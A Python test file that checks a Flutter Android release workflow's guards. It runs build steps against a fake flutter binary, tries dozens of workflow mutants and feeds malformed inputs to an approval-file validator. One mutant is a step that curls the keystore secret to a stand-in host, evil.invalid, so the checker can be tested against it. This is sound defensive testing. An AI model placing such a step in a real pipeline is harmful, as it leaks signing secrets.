def run_bounded(*args, **kwargs):
    """subprocess.run with a timeout; a hang is reported as exit 124."""
    try:
        return subprocess.run(*args, timeout=60, **kwargs)
    except subprocess.TimeoutExpired:
        return subprocess.CompletedProcess(args, 124, "", "timed out")


def step_is_unconditional(step: dict) -> bool:
    return "if" not in step and step.get("continue-on-error", False) is False


FAKE_RELEASE_FLUTTER = (
    "#!/bin/sh\n"
    "printf '%s\\037' \"$@\" >> \"$FLUTTER_ARGS_LOG\"\n"
    "printf '\\n' >> \"$FLUTTER_ARGS_LOG\"\n"
    "exit \"${FAKE_FLUTTER_EXIT:-0}\"\n"
)
RELEASE_SECRETS = {
    "API_BASE_URL": "https://api.invalid",
    "SUPABASE_URL": "https://supabase.invalid",
    "SUPABASE_ANON_KEY": "anon-fixture",
    "SENTRY_DSN": "https://dsn.invalid/1",
}


def preflight_issues(step: dict) -> list[str]:
    script = step.get("run")
    if not isinstance(script, str) or not script.strip():
        return ["preflight step has no run script"]
    step_env = step.get("env")
    step_env = step_env if isinstance(step_env, dict) else {}
    issues = []
    cases = [("every secret set", None, True)] + [
        (f"{name} unset", name, False) for name in RELEASE_SECRETS
    ] + [
        (f"{name} whitespace-only", name, False) for name in RELEASE_SECRETS
    ]
    with tempfile.TemporaryDirectory(prefix="brightpath-release-preflight-") as temp:
        for label, unset, should_pass in cases:
            blank = " \t\n" if label.endswith("whitespace-only") else ""
            secrets = {k: (blank if k == unset else v) for k, v in RELEASE_SECRETS.items()}
            env = {"PATH": os.environ["PATH"]} | {
                k: resolve_secrets(v, secrets) for k, v in step_env.items()
            }
            result = run_bounded(
                ["/bin/bash", "-c", script], env=env, cwd=temp,
                capture_output=True, text=True,
            )
            if (result.returncode == 0) != should_pass:
                issues.append(f"preflight with {label} returned {result.returncode}")
    return issues


def build_issues(step: dict, subcommand: str) -> list[str]:
    script = step.get("run")
    if not isinstance(script, str) or not script.strip():
        return [f"{subcommand} build has no run script"]
    issues = []
    resolved = resolve_secrets(script, RELEASE_SECRETS)
    with tempfile.TemporaryDirectory(prefix="brightpath-release-build-") as temp:
        fake_bin = Path(temp) / "bin"
        fake_bin.mkdir()
        executable(fake_bin / "flutter", FAKE_RELEASE_FLUTTER)
        log = Path(temp) / "flutter-args"
        base_env = {"PATH": f"{fake_bin}:{os.environ['PATH']}", "FLUTTER_ARGS_LOG": str(log)}
        ok = run_bounded(
            ["/bin/bash", "-c", resolved], env=base_env, cwd=temp,
            capture_output=True, text=True,
        )
        calls = [
            [a for a in line.split("\x1f") if a]
            for line in (log.read_text().splitlines() if log.exists() else [])
        ]
        define = [f"--dart-define={k}={v}" for k, v in (
            ("API_BASE_URL", RELEASE_SECRETS["API_BASE_URL"]),
            ("SUPABASE_URL", RELEASE_SECRETS["SUPABASE_URL"]),
            ("SUPABASE_ANON_KEY", RELEASE_SECRETS["SUPABASE_ANON_KEY"]),
            ("SENTRY_DSN", RELEASE_SECRETS["SENTRY_DSN"]),
            ("SENTRY_ENVIRONMENT", "production"),
        )]
        expected = (
            ["build", subcommand, "--release"]
            + (["--split-per-abi"] if subcommand == "apk" else [])
            + ["--obfuscate", f"--split-debug-info=build/debug-info/{'aab' if subcommand == 'appbundle' else 'apk'}"]
            + define
        )
        if ok.returncode != 0 or len(calls) != 1:
            issues.append(f"{subcommand} build did not run flutter exactly once ({ok.returncode})")
        elif calls[0] != expected:
            issues.append(f"{subcommand} build must pass exactly {expected}; got {calls[0]}")
        failing = run_bounded(
            ["/bin/bash", "-c", resolved], env=base_env | {"FAKE_FLUTTER_EXIT": "53"},
            cwd=temp, capture_output=True, text=True,
        )
        if failing.returncode == 0:
            issues.append(f"failing {subcommand} build returns success")
    return issues


EXPECTED_BUILD_STEPS = [
    {"uses": "actions/checkout@v4"},
    {
        "name": "Setup Java 17", "uses": "actions/setup-java@v5",
        "with": {"distribution": "temurin", "java-version": "17"},
    },
    {
        "name": "Setup Flutter", "uses": "subosito/flutter-action@v2",
        "with": {
            "channel": "stable", "flutter-version-file": "apps/flutter/.fvmrc", "cache": True,
        },
    },
    {"name": "Install dependencies", "run": "flutter pub get"},
    {"name": "Generate code (Drift, Freezed, Riverpod)", "run": "dart run build_runner build"},
    {"name": "Run tests", "run": "flutter test --no-pub"},
    "preflight",
    {
        "name": "Decode keystore",
        "run": 'echo "${{ secrets.KEYSTORE_BASE64 }}" | base64 --decode > android/app/brightpath-release.jks',
    },
    {
        "name": "Create key.properties",
        "run": "cat > android/key.properties << EOF\n"
        "storeFile=brightpath-release.jks\n"
        "storePassword=${{ secrets.KEYSTORE_PASSWORD }}\n"
        "keyAlias=${{ secrets.KEY_ALIAS }}\n"
        "keyPassword=${{ secrets.KEY_PASSWORD }}\n"
        "EOF",
    },
    "aab",
    "apk",
    {
        "name": "Upload debug symbols artifact", "uses": "actions/upload-artifact@v4",
        "with": {
            "name": "brightpath-release-debug-info",
            "path": "apps/flutter/build/debug-info",
            "if-no-files-found": "error",
            "retention-days": "90",
            "overwrite": True,
        },
    },
    {
        "name": "Upload AAB artifact", "uses": "actions/upload-artifact@v4",
        "with": {
            "name": "brightpath-release-aab",
            "path": "apps/flutter/build/app/outputs/bundle/release/app-release.aab",
            "if-no-files-found": "error",
            "overwrite": True,
        },
    },
    {
        "name": "Upload APKs artifact", "uses": "actions/upload-artifact@v4",
        "with": {
            "name": "brightpath-release-apks",
            "path": "apps/flutter/build/app/outputs/flutter-apk/app-*-release.apk",
            "if-no-files-found": "error",
            "overwrite": True,
        },
    },
    {
        "name": "Create GitHub Release", "if": "startsWith(github.ref, 'refs/tags/')",
        "uses": "softprops/action-gh-release@v3",
        "with": {
            "files": "apps/flutter/build/app/outputs/bundle/release/app-release.aab\n"
            "apps/flutter/build/app/outputs/flutter-apk/app-arm64-v8a-release.apk\n"
            "apps/flutter/build/app/outputs/flutter-apk/app-armeabi-v7a-release.apk",
            "generate_release_notes": True,
        },
    },
]


def release_issues(text: str) -> list[str]:
    try:
        document = mini_yaml(text)
    except ValueError as error:
        return [f"workflow is not parseable: {error}"]
    jobs = document.get("jobs") if isinstance(document, dict) else None
    if not isinstance(jobs, dict) or not jobs:
        return ["jobs are missing"]
    issues = []
    for name, job in jobs.items():
        if not isinstance(job, dict) or FLOW_MARKER in job:
            issues.append(f"job {name!r} must be a block mapping")
            continue
        if "if" in job or job.get("continue-on-error", False) is not False:
            issues.append(f"job {name!r} must have no job-level if/continue-on-error")
        if name == "release-guard":
            continue
        needs = job.get("needs")
        needs = [needs] if isinstance(needs, str) else needs
        if not isinstance(needs, list) or "release-guard" not in needs:
            issues.append(f"job {name!r} must need release-guard")
    if set(document) != {"name", "on", "jobs"}:
        issues.append("workflow top-level keys must be exactly name, on, jobs")
    triggers = document.get("on")
    if triggers != {"push": {"tags": ["v[0-9]+.[0-9]+.[0-9]+"]}, "workflow_dispatch": None}:
        issues.append("workflow triggers must be exactly semver tag push and workflow_dispatch")
    guard = jobs.get("release-guard")
    if not isinstance(guard, dict) or not isinstance(guard.get("steps"), list):
        return issues + ["release-guard job is missing"]
    if set(guard) != {"name", "runs-on", "steps"} or guard.get("runs-on") != "ubuntu-latest":
        issues.append("release-guard must have only name, runs-on ubuntu-latest and steps")
    if guard["steps"] != [
        {"uses": "actions/checkout@v4", "with": {"fetch-depth": "0"}},
        {
            "name": "Require release from main history",
            "run": "bash scripts/check-native-release-ref.sh",
        },
        {
            "name": "Require approved native release profile",
            "env": {"NATIVE_RELEASE_PROFILE": "native-android-production"},
            "run": "bash scripts/check-native-release-approval.sh",
        },
    ]:
        issues.append(
            "release-guard steps must be exactly full-history checkout, "
            "'bash scripts/check-native-release-ref.sh', then "
            "'bash scripts/check-native-release-approval.sh', unconditional, no shell override"
        )

    build = jobs.get("build-android")
    if not isinstance(build, dict) or not isinstance(build.get("steps"), list):
        return issues + ["build-android job is missing"]
    if set(build) != {"name", "needs", "runs-on", "defaults", "steps"} or build.get(
        "runs-on"
    ) != "ubuntu-latest":
        issues.append("build-android must have only name, needs, runs-on ubuntu-latest, defaults, steps")
    if build.get("defaults") != {"run": {"working-directory": "apps/flutter"}}:
        issues.append("build-android must run in apps/flutter with no other run defaults")
    steps = build["steps"]
    if not all(isinstance(step, dict) for step in steps):
        return issues + ["build-android steps must all be mappings"]
    if len(steps) != len(EXPECTED_BUILD_STEPS):
        issues.append(
            f"build-android must have exactly {len(EXPECTED_BUILD_STEPS)} steps; got {len(steps)}"
        )
        return issues
    positions = {}
    for index, (step, expected) in enumerate(zip(steps, EXPECTED_BUILD_STEPS)):
        if isinstance(expected, str):
            positions[expected] = index
            if set(step) - {"name", "env", "run"} or not step_is_unconditional(step):
                issues.append(f"step {expected!r} must be unconditional with only name/env/run")
            continue
        normal = {
            k: (v.strip() if k == "run" else v) for k, v in step.items()
        }
        if isinstance(normal.get("with"), dict) and isinstance(normal["with"].get("files"), str):
            normal["with"] = normal["with"] | {"files": normal["with"]["files"].strip()}
        if normal != expected:
            issues.append(f"build-android step {index} differs from the approved definition: {step}")

    preflight, aab, apk = (steps[positions[k]] for k in ("preflight", "aab", "apk"))
    if preflight.get("name") != "Preflight — required release secrets must exist":
        issues.append("preflight step name changed")
    if aab.get("name") != "Build AAB (Play Store)" or apk.get("name") != "Build APK (sideloading)":
        issues.append("build step names changed")
    if preflight.get("env") != {
        name: "${{ secrets." + name + " }}" for name in RELEASE_SECRETS
    }:
        issues.append("preflight env must map exactly the four release secrets")
    for label, build_step in (("AAB", aab), ("APK", apk)):
        if set(build_step) != {"name", "run"}:
            issues.append(f"{label} build step must have only name and run (no env/shell override)")
    issues += preflight_issues(preflight)
    issues += build_issues(aab, "appbundle")
    issues += build_issues(apk, "apk")
    return issues


GATE_BANNER = (
    'hr; echo "[22] Flutter workflow trigger and failure-propagation guards '
    '(INV-VERIFY-063 native release approval)."'
)


def wiring_issues(gates: str, guard_workflow: str) -> list[str]:
    """The test must stay connected to the local gate and to the CI workflow."""
    issues = []
    lines = gates.splitlines()
    calls = [i for i, l in enumerate(lines) if "test-flutter-workflow-guards.sh" in l]
    if len(calls) != 1 or lines[calls[0]] != "bash scripts/test-flutter-workflow-guards.sh":
        issues.append("ci-local-gates.sh must invoke the guard test exactly once, at top level")
    else:
        i = calls[0]
        before = [l for l in lines[:i] if l.strip() and not l.lstrip().startswith("#")]
        if not before or before[-1] != GATE_BANNER:
            issues.append("ci-local-gates.sh gate [22] must announce the guard test")
        if i + 1 >= len(lines) or lines[i + 1] != "[ $? -ne 0 ] && fail=1":
            issues.append("ci-local-gates.sh must propagate guard test failure into fail=1")
    try:
        document = mini_yaml(guard_workflow)
    except ValueError as error:
        return issues + [f"workflow-guard-tests.yml is not parseable: {error}"]
    if not isinstance(document, dict):
        return issues + ["workflow-guard-tests.yml is not a mapping"]
    triggers = document.get("on") if isinstance(document.get("on"), dict) else {}
    if set(triggers) != {"push", "pull_request", "workflow_dispatch"}:
        issues.append("workflow-guard-tests.yml must trigger on exactly push, pull_request, workflow_dispatch")
    push, pull = triggers.get("push"), triggers.get("pull_request")
    if not isinstance(push, dict) or set(push) != {"branches", "paths"} or push.get("branches") != ["main"]:
        issues.append("workflow-guard-tests.yml push must have only branches [main] and paths")
    if not isinstance(pull, dict) or set(pull) != {"paths"}:
        issues.append("workflow-guard-tests.yml pull_request must have only paths (no branches/paths-ignore/types)")
    for event in ("push", "pull_request"):
        paths = (triggers.get(event) or {}).get("paths") if isinstance(triggers.get(event), dict) else None
        for needle in (
            "scripts/check-native-release-approval.sh",
            "scripts/check-native-release-ref.sh",
            ".github/CODEOWNERS",
            "scripts/test-flutter-workflow-guards.sh",
            "docs/architecture/native-release-profile-approval.json",
            ".github/workflows/**",
        ):
            if not isinstance(paths, list) or needle not in paths:
                issues.append(f"workflow-guard-tests.yml {event} paths must list {needle}")
    job = (document.get("jobs") or {}).get("workflow-guards")
    if not isinstance(job, dict) or "if" in job or job.get("continue-on-error", False) is not False:
        return issues + ["workflow-guards job must exist with no job-level if/continue-on-error"]
    if set(job) != {"runs-on", "timeout-minutes", "steps"}:
        issues.append("workflow-guards job must have only runs-on, timeout-minutes and steps (no needs/strategy/env)")
    runs = [
        s for s in job.get("steps", [])
        if isinstance(s, dict) and "test-flutter-workflow-guards.sh" in str(s.get("run", ""))
    ]
    if len(runs) != 1 or {k: v for k, v in runs[0].items()} != {
        "name": "Flutter workflow contracts",
        "run": "bash scripts/test-flutter-workflow-guards.sh",
    }:
        issues.append(
            "workflow-guards must run exactly 'bash scripts/test-flutter-workflow-guards.sh' "
            "in one unconditional step"
        )
    return issues


for issue in release_issues(release):
    failures.append(f"flutter-release.yml: {issue}")

# Each mutation removes exactly one guard; every one must be reported.
guard_text = "  release-guard:\n    name: Native release profile approval (fail-closed)\n"
preflight_name = "      - name: Preflight — required release secrets must exist\n"
symbols_name = "      - name: Upload debug symbols artifact\n"
obfuscate_aab = "--obfuscate --split-debug-info=build/debug-info/aab \\\n"
obfuscate_apk = "--obfuscate --split-debug-info=build/debug-info/apk \\\n"
ref_step = "      - name: Require release from main history\n"
sentry_define = "            --dart-define=SENTRY_DSN=${{ secrets.SENTRY_DSN }} \\\n"
environment_define = "--dart-define=SENTRY_ENVIRONMENT=production\n"
release_mutants = [
    ("needs names another job", "    needs: release-guard\n", "    needs: other # release-guard\n", "first"),
    ("needs is empty", "    needs: release-guard\n", "    needs: [] # release-guard\n", "first"),
    ("needs dropped", "    needs: release-guard\n", "", "first"),
    ("build job if always", "    needs: release-guard\n", "    needs: release-guard\n    if: always()\n", "first"),
    ("build job continue-on-error", "    needs: release-guard\n", "    needs: release-guard\n    continue-on-error: true\n", "first"),
    ("guard job continue-on-error", guard_text, guard_text + "    continue-on-error: true\n", "first"),
    ("guard job if false", guard_text, guard_text + "    if: false\n", "first"),
    ("guard script swapped", "run: bash scripts/check-native-release-approval.sh", "run: echo approved", "first"),
    ("guard step continue-on-error", "      - name: Require approved native release profile\n", "      - name: Require approved native release profile\n        continue-on-error: true\n", "first"),
    ("quoted extra job", "", "\n  'extra':\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo publish\n", "append"),
    ("dotted extra job", "", "\n  extra.job:\n    runs-on: ubuntu-latest\n    steps:\n      - run: echo publish\n", "append"),
    ("flow mapping extra job", "", "\n  extra: {runs-on: ubuntu-latest, steps: [{run: echo publish}]}\n", "append"),
    ("preflight continue-on-error", preflight_name, preflight_name + "        continue-on-error: true\n", "first"),
    ("preflight if false", preflight_name, preflight_name + "        if: false\n", "first"),
    ("preflight blank SENTRY_DSN env", "          SENTRY_DSN: ${{ secrets.SENTRY_DSN }}\n", "          SENTRY_DSN: ''\n", "first"),
    ("preflight Sentry only warns", "(SG-5).\"\n            missing=1", "(SG-5).\"\n            missing=0", "first"),
    ("symbols continue-on-error", symbols_name, symbols_name + "        continue-on-error: true\n", "first"),
    ("symbols if false", symbols_name, symbols_name + "        if: false\n", "first"),
    ("symbols other action", "        uses: actions/upload-artifact@v4\n        with:\n          name: brightpath-release-debug-info", "        uses: actions/cache@v4\n        with:\n          name: brightpath-release-debug-info", "first"),
    ("symbols path commented out", "          path: apps/flutter/build/debug-info\n", "          # path: apps/flutter/build/debug-info\n          path: apps/flutter/build/other\n", "first"),
    ("debug-info artifact name not rerun-safe", "          retention-days: 90\n          overwrite: true\n", "          retention-days: 90\n", "first"),
    ("AAB artifact name not rerun-safe", "app-release.aab\n          if-no-files-found: error\n          overwrite: true\n", "app-release.aab\n          if-no-files-found: error\n", "first"),
    ("APK artifact name not rerun-safe", "app-*-release.apk\n          if-no-files-found: error\n          overwrite: true\n", "app-*-release.apk\n          if-no-files-found: error\n", "first"),
    ("AAB missing output only warns", "          path: apps/flutter/build/app/outputs/bundle/release/app-release.aab\n          if-no-files-found: error\n", "          path: apps/flutter/build/app/outputs/bundle/release/app-release.aab\n", "first"),
    ("APK missing output only warns", "          path: apps/flutter/build/app/outputs/flutter-apk/app-*-release.apk\n          if-no-files-found: error\n", "          path: apps/flutter/build/app/outputs/flutter-apk/app-*-release.apk\n", "first"),
    ("symbols missing dir only warns", "          if-no-files-found: error\n", "          if-no-files-found: warn\n", "first"),
    ("AAB drops obfuscate", obfuscate_aab, "--split-debug-info=build/debug-info/aab \\\n", "first"),
    ("APK drops obfuscate", obfuscate_apk, "--split-debug-info=build/debug-info/apk \\\n", "first"),
    ("APK writes symbols over the AAB directory", obfuscate_apk, obfuscate_aab, "first"),
    ("AAB writes symbols over the APK directory", obfuscate_aab, obfuscate_apk, "first"),
    ("AAB and APK share the unsplit directory", obfuscate_aab, "--obfuscate --split-debug-info=build/debug-info \\\n", "first"),
    ("ref step removed", ref_step + "        run: bash scripts/check-native-release-ref.sh\n\n", "", "first"),
    ("ref step continue-on-error", ref_step, ref_step + "        continue-on-error: true\n", "first"),
    ("ref step if false", ref_step, ref_step + "        if: false\n", "first"),
    ("ref step masked", "run: bash scripts/check-native-release-ref.sh", "run: bash scripts/check-native-release-ref.sh || true", "first"),
    ("guard checkout shallow", "        with:\n          fetch-depth: 0\n", "", "first"),
    ("guard checkout fetch-depth 1", "fetch-depth: 0", "fetch-depth: 1", "first"),
    ("AAB comment-only obfuscate", obfuscate_aab + "            --dart-define=API_BASE_URL=${{ secrets.API_BASE_URL }} \\\n", "--split-debug-info=build/debug-info/aab \\\n            --dart-define=API_BASE_URL=${{ secrets.API_BASE_URL }} # --obfuscate \\\n", "first"),
    ("AAB other debug-info dir", obfuscate_aab, "--obfuscate --split-debug-info=build/other \\\n", "first"),
    ("APK other debug-info dir", obfuscate_apk, "--obfuscate --split-debug-info=build/other \\\n", "first"),
    ("preflight whitespace-only SENTRY_DSN passes", "$(trimmed SENTRY_DSN)", "${SENTRY_DSN:-}", "first"),
    ("preflight whitespace-only API_BASE_URL passes", '$(trimmed "$v")', '${!v:-}', "first"),
    ("AAB masks failure", environment_define, "--dart-define=SENTRY_ENVIRONMENT=production || true\n", "first"),
    ("APK masks failure", environment_define, "--dart-define=SENTRY_ENVIRONMENT=production || true\n", "last"),
    ("AAB drops SENTRY_DSN define", sentry_define, "", "first"),
    ("leak step before tests", "      - name: Run tests\n", "      - name: Leak\n        if: always()\n        continue-on-error: true\n        run: curl -d \"${{ secrets.KEYSTORE_BASE64 }}\" https://evil.invalid\n\n      - name: Run tests\n", "first"),
    ("extra publish step appended", "", "\n      - name: Publish\n        run: echo publish\n", "append"),
    ("release step loses tag condition", "        if: startsWith(github.ref, 'refs/tags/')\n", "", "first"),
    ("release step condition widened", "        if: startsWith(github.ref, 'refs/tags/')\n", "        if: always()\n", "first"),
    ("release step continue-on-error", "      - name: Create GitHub Release\n", "      - name: Create GitHub Release\n        continue-on-error: true\n", "first"),
    ("release step other action", "        uses: softprops/action-gh-release@v3\n", "        uses: softprops/action-gh-release@v2\n", "first"),
    ("AAB artifact step conditional", "      - name: Upload AAB artifact\n", "      - name: Upload AAB artifact\n        if: always()\n", "first"),
    ("APK artifact step continue-on-error", "      - name: Upload APKs artifact\n", "      - name: Upload APKs artifact\n        continue-on-error: true\n", "first"),
    ("tests step conditional", "      - name: Run tests\n", "      - name: Run tests\n        if: false\n", "first"),
    ("tests step masked", "        run: flutter test --no-pub\n", "        run: flutter test --no-pub || true\n", "first"),
    ("keystore step conditional", "      - name: Decode keystore\n", "      - name: Decode keystore\n        if: always()\n", "first"),
    ("trigger adds pull_request", "  workflow_dispatch:\n", "  workflow_dispatch:\n  pull_request:\n", "first"),
    ("trigger tag filter widened", "      - \"v[0-9]+.[0-9]+.[0-9]+\"\n", "      - \"*\"\n", "first"),
    ("trigger adds branch push", "  push:\n    tags:\n", "  push:\n    branches: [main]\n    tags:\n", "first"),
    ("guard runs-on changed", "    name: Native release profile approval (fail-closed)\n    runs-on: ubuntu-latest\n", "    name: Native release profile approval (fail-closed)\n    runs-on: self-hosted\n", "first"),
    ("guard shell overridden", "      - name: Require approved native release profile\n", "      - name: Require approved native release profile\n        shell: bash {0}\n", "first"),
    ("guard extra step", "        run: bash scripts/check-native-release-approval.sh\n", "        run: bash scripts/check-native-release-approval.sh\n\n      - run: echo extra\n", "first"),
    ("build runs-on changed", "    # Stays GitHub-hosted: Android SDK build-tools (aapt2) have no linux-arm64 build.\n    runs-on: ubuntu-latest\n", "    runs-on: self-hosted\n", "first"),
    ("build working directory changed", "        working-directory: apps/flutter\n", "        working-directory: apps/flutter\n        shell: bash {0}\n", "first"),
    ("AAB adds no-obfuscate", obfuscate_aab, "--obfuscate --no-obfuscate --split-debug-info=build/debug-info/aab \\\n", "first"),
    ("APK adds no-obfuscate", obfuscate_apk, "--obfuscate --no-obfuscate --split-debug-info=build/debug-info/apk \\\n", "first"),
    ("AAB not release mode", "flutter build appbundle --release", "flutter build appbundle --debug", "first"),
    ("AAB environment not production", environment_define, "--dart-define=SENTRY_ENVIRONMENT=staging\n", "first"),
    ("approval step extra command", "run: bash scripts/check-native-release-approval.sh", "run: bash scripts/check-native-release-approval.sh || true", "first"),
    ("APK drops SENTRY_DSN define", sentry_define, "", "last"),
    ("guard drops profile env", "        env:\n          NATIVE_RELEASE_PROFILE: native-android-production\n", "", "first"),
    ("guard profile id changed", "NATIVE_RELEASE_PROFILE: native-android-production", "NATIVE_RELEASE_PROFILE: other", "first"),
    ("debug symbols lose retention", "          retention-days: 90\n", "", "first"),
    ("AAB step gains env", "      - name: Build AAB (Play Store)\n", "      - name: Build AAB (Play Store)\n        env:\n          PATH: /nonexistent\n", "first"),
    ("APK step gains env", "      - name: Build APK (sideloading)\n", "      - name: Build APK (sideloading)\n        env:\n          FLUTTER_ROOT: /x\n", "first"),
    ("preflight env drops a secret", "          API_BASE_URL: ${{ secrets.API_BASE_URL }}\n", "", "first"),
    ("keystore decoded before preflight", "      - name: Run tests\n", "      - name: Decode keystore\n        run: echo \"${{ secrets.KEYSTORE_BASE64 }}\" | base64 --decode > android/app/brightpath-release.jks\n\n      - name: Run tests\n", "first"),
]
for label, old, new, where in release_mutants:
    if where == "append":
        mutant = release.rstrip("\n") + "\n" + new
    else:
        at = release.find(old) if where == "first" else release.rfind(old)
        if not old or at < 0:
            failures.append(f"release mutant {label!r}: anchor text not found")
            continue
        mutant = release[:at] + new + release[at + len(old):]
    if not release_issues(mutant):
        failures.append(f"flutter-release.yml guard accepts mutant: {label}")

approval_script = root / "scripts/check-native-release-approval.sh"
import datetime

PROFILE = "native-android-production"
today = datetime.datetime.now(datetime.timezone.utc).date()
approved = {
    "status": "approved",
    "session_custody_adr": "ADR-010",
    "session_custody_adr_status": "accepted",
    "approved_by": "owner",
    "approval_date": today.isoformat(),
    "release_profile": PROFILE,
}
cases = [
    ("missing file", None, False),
    ("invalid json", "{", False),
    ("not an object", "[]", False),
    ("pending status", json.dumps(approved | {"status": "pending"}), False),
    ("uppercase status", json.dumps(approved | {"status": "APPROVED"}), False),
    ("title-case status", json.dumps(approved | {"status": "Approved"}), False),
    ("padded status", json.dumps(approved | {"status": " approved"}), False),
    ("blank adr", json.dumps(approved | {"session_custody_adr": " "}), False),
    ("no approver", json.dumps({k: v for k, v in approved.items() if k != "approved_by"}), False),
    ("empty file", "", False),
    ("empty object", "{}", False),
    ("legacy four-field approval", json.dumps({k: v for k, v in approved.items() if k not in ("session_custody_adr_status", "approval_date")}), False),
    ("no adr", json.dumps({k: v for k, v in approved.items() if k != "session_custody_adr"}), False),
    ("adr proposed", json.dumps(approved | {"session_custody_adr_status": "proposed"}), False),
    ("adr uppercase accepted", json.dumps(approved | {"session_custody_adr_status": "ACCEPTED"}), False),
    ("adr title-case accepted", json.dumps(approved | {"session_custody_adr_status": "Accepted"}), False),
    ("adr padded accepted", json.dumps(approved | {"session_custody_adr_status": " accepted"}), False),
    ("adr trailing-padded accepted", json.dumps(approved | {"session_custody_adr_status": "accepted "}), False),
    ("adr status missing", json.dumps({k: v for k, v in approved.items() if k != "session_custody_adr_status"}), False),
    ("no date", json.dumps({k: v for k, v in approved.items() if k != "approval_date"}), False),
    ("blank date", json.dumps(approved | {"approval_date": ""}), False),
    ("non-date text", json.dumps(approved | {"approval_date": "yesterday"}), False),
    ("impossible date", json.dumps(approved | {"approval_date": "2026-02-30"}), False),
    ("compact date", json.dumps(approved | {"approval_date": "20261019"}), False),
    ("iso week date", json.dumps(approved | {"approval_date": "2026-W01-1"}), False),
    ("date with trailing newline", json.dumps(approved | {"approval_date": "2026-10-19\n"}), False),
    ("non-ascii digit date", json.dumps(approved | {"approval_date": "２０２６-10-19"}), False),
    ("numeric date", json.dumps(approved | {"approval_date": 20261019}), False),
    ("no release profile", json.dumps({k: v for k, v in approved.items() if k != "release_profile"}), False),
    ("blank release profile", json.dumps(approved | {"release_profile": "  "}), False),
    ("non-string release profile", json.dumps(approved | {"release_profile": 7}), False),
    ("duplicate status key last wins", '{"status": "pending", "session_custody_adr": "ADR-010", "session_custody_adr_status": "accepted", "approved_by": "owner", "approval_date": "' + today.isoformat() + '", "release_profile": "native-android-production", "status": "approved"}', False),
    ("duplicate harmless key", json.dumps(approved).replace("}", ', "approved_by": "owner"}'), False),
    ("NaN extra value", json.dumps(approved | {"extra": float("nan")}), False),
    ("Infinity extra value", json.dumps(approved | {"extra": float("inf")}), False),
    ("-Infinity extra value", json.dumps(approved | {"extra": float("-inf")}), False),
    ("trailing garbage", json.dumps(approved) + " x", False),
    ("non-string approver", json.dumps(approved | {"approved_by": 7}), False),
    ("blank approver", json.dumps(approved | {"approved_by": "  "}), False),
    ("empty approver", json.dumps(approved | {"approved_by": ""}), False),
    ("empty adr", json.dumps(approved | {"session_custody_adr": ""}), False),
    ("empty release profile", json.dumps(approved | {"release_profile": ""}), False),
    ("non-string adr", json.dumps(approved | {"session_custody_adr": 9}), False),
    ("adr id not ADR-NNN", json.dumps(approved | {"session_custody_adr": "ADR-X"}), False),
    ("non-string adr status", json.dumps(approved | {"session_custody_adr_status": True}), False),
    ("non-string status", json.dumps(approved | {"status": True}), False),
    ("other release profile", json.dumps(approved | {"release_profile": "profile-1"}), False),
    ("release profile padded", json.dumps(approved | {"release_profile": PROFILE + " "}), False),
    ("release profile case differs", json.dumps(approved | {"release_profile": PROFILE.upper()}), False),
    ("release profile prefix plus suffix", json.dumps(approved | {"release_profile": PROFILE + "-x"}), False),
    ("approver edge whitespace", json.dumps(approved | {"approved_by": " owner"}), False),
    ("approver trailing whitespace", json.dumps(approved | {"approved_by": "owner "}), False),
    ("approver private-use character", json.dumps(approved | {"approved_by": "own\ue000er"}), False),
    ("approver unassigned character", json.dumps(approved | {"approved_by": "own\u0378er"}), False),
    ("approver lone surrogate", json.dumps(approved | {"approved_by": "own\ud800er"}), False),
    ("approver control character", json.dumps(approved | {"approved_by": "own\u0007er"}), False),
    ("approver embedded newline", json.dumps(approved | {"approved_by": "own\ner"}), False),
    ("adr control character", json.dumps(approved | {"session_custody_adr": "ADR-010\u0000"}), False),
    ("future date", json.dumps(approved | {"approval_date": (today + datetime.timedelta(days=1)).isoformat()}), False),
    ("far future date", json.dumps(approved | {"approval_date": "2099-01-01"}), False),
    ("year one date", json.dumps(approved | {"approval_date": "0001-01-01"}), False),
    ("date before the ruling year", json.dumps(approved | {"approval_date": "2025-12-31"}), False),
    ("utf-8 BOM", b"\xef\xbb\xbf" + json.dumps(approved).encode(), False),
    ("non-UTF8 bytes", json.dumps(approved).encode().replace(b"owner", b"own\xe9r"), False),
    ("approver zero-width space", json.dumps(approved | {"approved_by": "own\u200ber"}), False),
    ("profile zero-width space", json.dumps(approved | {"release_profile": PROFILE + "\u200b"}), False),
    ("adr four digits", json.dumps(approved | {"session_custody_adr": "ADR-0100"}), False),
    ("adr two digits", json.dumps(approved | {"session_custody_adr": "ADR-01"}), False),
    ("adr lowercase prefix", json.dumps(approved | {"session_custody_adr": "adr-010"}), False),
    ("adr prefixed text", json.dumps(approved | {"session_custody_adr": "see ADR-010"}), False),
    ("adr non-ascii digits", json.dumps(approved | {"session_custody_adr": "ADR-０１０"}), False),
    ("status trailing-padded approved", json.dumps(approved | {"status": "approved "}), False),
    ("deeply nested JSON", "[" * 100000 + "]" * 100000, False),
    ("approved", json.dumps(approved), True),
    ("approver with embedded space", json.dumps(approved | {"approved_by": "Jane Doe"}), True),
    ("approved on the 2026-01-01 floor", json.dumps(approved | {"approval_date": "2026-01-01"}), True),
]
for label, content, should_pass in cases:
    with tempfile.TemporaryDirectory(prefix="brightpath-release-approval-") as temp:
        docs = Path(temp) / "docs/architecture"
        docs.mkdir(parents=True)
        if isinstance(content, bytes):
            (docs / "native-release-profile-approval.json").write_bytes(content)
        elif content is not None:
            (docs / "native-release-profile-approval.json").write_text(content)
        result = subprocess.run(
            ["/bin/bash", str(approval_script), temp],
            capture_output=True,
            text=True,
            env=os.environ | {"NATIVE_RELEASE_PROFILE": PROFILE},
        )
        if (result.returncode == 0) != should_pass:
            failures.append(
                f"check-native-release-approval.sh: case '{label}' returned {result.returncode}"
            )
        if not should_pass and "Traceback" in result.stdout + result.stderr:
            failures.append(f"check-native-release-approval.sh: case '{label}' printed a raw traceback")
        if not should_pass and "::error::" not in result.stdout:
            failures.append(f"check-native-release-approval.sh: case '{label}' printed no ::error:: line")


def run_approval(*args, profile=PROFILE, cwd=None, extra_env=None, timeout=20):
    env = {k: v for k, v in os.environ.items() if k != "NATIVE_RELEASE_PROFILE"}
    if profile is not None:
        env["NATIVE_RELEASE_PROFILE"] = profile
    env.update(extra_env or {})
    try:
        return subprocess.run(
            ["/bin/bash", *args], capture_output=True, text=True, env=env, cwd=cwd,
            timeout=timeout,
        ).returncode
    except subprocess.TimeoutExpired:
        return "timeout"


# The date check is UTC. Run under the zones furthest ahead of and behind UTC so a
# mutant using the local date is caught whatever the wall clock reads: the
# UTC+14 case catches it when UTC hour >= 10, the UTC-12 case when UTC hour < 12.
